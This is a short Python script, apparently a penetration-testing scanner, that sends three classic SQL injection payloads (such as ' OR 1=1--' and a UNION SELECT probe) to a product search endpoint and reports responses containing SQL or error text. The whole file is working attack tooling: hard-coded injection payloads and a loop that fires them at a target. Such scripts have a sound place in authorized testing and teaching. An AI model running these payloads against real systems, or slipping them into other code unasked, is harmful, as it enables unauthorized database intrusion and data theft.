import requests

SQL_PAYLOADS = [
    "' OR 1=1--",
    "' UNION SELECT NULL--",
    "\" OR \"1\"=\"1"
]

class SQLInjectionTester:
    def __init__(self, base_url):
        self.base = base_url.rstrip("/")
        self.search_api = f"{self.base}/rest/products/search"

    def test_sql(self):
        print("[*] Testing SQL Injection...")
        for payload in SQL_PAYLOADS:
            try:
                r = requests.get(self.search_api, params={"q": payload}, timeout=5)
                if "sql" in r.text.lower() or "error" in r.text.lower():
                    print("[!] SQLi Response Detected:", payload)
                else:
                    print("[*] No SQLi found for:", payload)
            except Exception as e:
                print("[-] SQL test error:", e)
